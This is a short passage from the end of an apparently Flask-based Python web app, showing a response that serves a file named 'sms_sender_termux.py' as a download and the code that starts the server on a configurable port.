        headers={"Content-Disposition": "attachment;filename=sms_sender_termux.py"}
    )

if __name__ == "__main__":
    port = int(os.environ.get("PORT", 10000))
    app.run(host="0.0.0.0", port=port)
